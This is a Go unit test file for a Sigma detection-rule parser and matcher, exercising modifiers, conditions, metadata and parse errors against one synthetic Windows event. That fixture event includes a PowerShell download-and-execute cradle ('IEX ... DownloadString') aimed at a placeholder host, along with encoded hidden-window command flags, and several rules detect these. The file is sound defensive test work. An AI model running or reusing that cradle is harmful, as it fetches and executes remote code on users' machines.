package sigma

import (
	"encoding/json"
	"testing"
)

func ev(t *testing.T, s string) map[string]any {
	t.Helper()
	var m map[string]any
	if err := json.Unmarshal([]byte(s), &m); err != nil {
		t.Fatal(err)
	}
	return m
}

const psEvent = `{"class":"process_activity","activity":"launch","os":"windows","severity":0,
 "process":{"pid":4242,"name":"powershell.exe","path":"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe","cmd_line":"powershell.exe -NoP -W Hidden -enc SQBFAFgA","user":"bob","sha256":"abc123",
   "script":{"content_excerpt":"IEX (New-Object Net.WebClient).DownloadString('http://x')"}},
 "actor":{"process":{"path":"C:\\Windows\\explorer.exe","cmd_line":"explorer.exe"}},
 "network":{"dst_ip":"10.1.2.3","dst_port":4444}}`

func TestRules(t *testing.T) {
	cases := []struct {
		name string
		rule string
		want bool
	}{
		{"contains+endswith alias", `
title: t
logsource: {category: process_creation, product: windows}
detection:
  sel:
    Image|endswith: '\powershell.exe'
    CommandLine|contains: ['-enc', '-encodedcommand']
  condition: sel`, true},
		{"all modifier", `
title: t
detection:
  sel:
    CommandLine|contains|all: ['-nop', '-w hidden', '-enc']
  condition: sel`, true},
		{"all modifier fails", `
title: t
detection:
  sel:
    CommandLine|contains|all: ['-nop', 'bypass']
  condition: sel`, false},
		{"not filter", `
title: t
detection:
  sel: {Image|endswith: powershell.exe}
  filter: {ParentImage|endswith: '\explorer.exe'}
  condition: sel and not filter`, false},
		{"1 of pattern", `
title: t
detection:
  sel_a: {User: alice}
  sel_b: {User: BOB}
  condition: 1 of sel*`, true},
		{"all of them", `
title: t
detection:
  a: {process.name: powershell.exe}
  b: {process.user: bob}
  condition: all of them`, true},
		{"list of maps is OR", `
title: t
detection:
  sel:
    - {process.name: cmd.exe}
    - {process.name: powershell.exe, process.user: bob}
  condition: sel`, true},
		{"startswith case-insensitive default", `
title: t
detection:
  sel: {CommandLine|startswith: 'POWERSHELL'}
  condition: sel`, true},
		{"cased", `
title: t
detection:
  sel: {CommandLine|contains|cased: 'POWERSHELL'}
  condition: sel`, false},
		{"regex", `
title: t
detection:
  sel: {CommandLine|re: 'sh(ell)?\.exe\s+-nop'}
  condition: sel`, true},
		{"numeric gt/lt", `
title: t
detection:
  hi: {DestinationPort|gt: 1024}
  lo: {DestinationPort|lt: 5000}
  condition: hi and lo`, true},
		{"numeric equality", `
title: t
detection:
  sel: {DestinationPort: 4444}
  condition: sel`, true},
		{"exists true", `
title: t
detection:
  sel: {process.script.content_excerpt|exists: true}
  condition: sel`, true},
		{"exists false", `
title: t
detection:
  sel: {dns.query|exists: false}
  condition: sel`, true},
		{"wildcard", `
title: t
detection:
  sel: {Image: '*\system32\\*\powershell.exe'}
  condition: sel`, true},
		{"parens/or", `
title: t
detection:
  a: {User: nobody}
  b: {User: bob}
  c: {process.name: nope}
  condition: (a or b) and not c`, true},
		{"sha256 alias", `
title: t
detection:
  sel: {sha256: ABC123}
  condition: sel`, true},
		{"script alias", `
title: t
detection:
  sel: {ScriptBlockText|contains: downloadstring}
  condition: sel`, true},
		{"null matches missing", `
title: t
detection:
  sel: {file.path: null}
  condition: sel`, true},
	}
	e := ev(t, psEvent)
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			r, err := Parse([]byte(c.rule))
			if err != nil {
				t.Fatal(err)
			}
			if got := r.Matches(e); got != c.want {
				t.Fatalf("got %v want %v", got, c.want)
			}
		})
	}
}

func TestMetadataAndLogsource(t *testing.T) {
	r, err := Parse([]byte(`
title: Encoded PowerShell
id: abc-1
level: high
tags: [attack.t1059.001, attack.execution, attack.T1027]
server_side: true
logsource: {category: process_creation, product: windows}
response: {action: kill_process, min_mode: prevent}
detection: {sel: {User: bob}, condition: sel}`))
	if err != nil {
		t.Fatal(err)
	}
	if r.Severity != 3 || !r.ServerSide || r.ID != "abc-1" || len(r.Mitre) != 2 || r.Mitre[0] != "T1059.001" || r.Mitre[1] != "T1027" {
		t.Fatalf("%+v", r)
	}
	if r.Response == nil || r.Response.Action != "kill_process" {
		t.Fatal("response ext")
	}
	if !r.AppliesTo("process_activity", "launch", "windows") || r.AppliesTo("process_activity", "terminate", "windows") ||
		r.AppliesTo("process_activity", "launch", "linux") || r.AppliesTo("file_activity", "launch", "windows") {
		t.Fatal("AppliesTo")
	}
}

func TestParseErrors(t *testing.T) {
	bad := []string{
		"title: t\ndetection: {sel: {a: b}, condition: nosuch}",
		"title: t\ndetection: {sel: {a|bogus: b}, condition: sel}",
		"title: t\ndetection: {sel: {a: b}}",
		"title: t\nlevel: nuclear\ndetection: {sel: {a: b}, condition: sel}",
		"title: t\ndetection: {sel: {a: b}, condition: '1 of nomatch*'}",
		"title: t\ndetection: {sel: {a|re: '('}, condition: sel}",
		"title: t\ndetection: {sel: {a: b}, condition: 'sel and'}",
		"title: t\nlogsource: {category: bogus}\ndetection: {sel: {a: b}, condition: sel}",
		"detection: {sel: {a: b}, condition: sel}",
		"title: t\ndetection: {sel: [keyword], condition: sel}",
	}
	for _, b := range bad {
		if _, err := Parse([]byte(b)); err == nil {
			t.Errorf("expected error for %q", b)
		}
	}
}

func TestWildcardEscapes(t *testing.T) {
	if !wildEq(`a\*b`, `a*b`) || wildEq(`a\*b`, `axb`) || !wildEq(`a?c`, `abc`) || wildEq(`a?c`, `ac`) || !wildEq(`*`, ``) {
		t.Fatal("wildcard")
	}
}
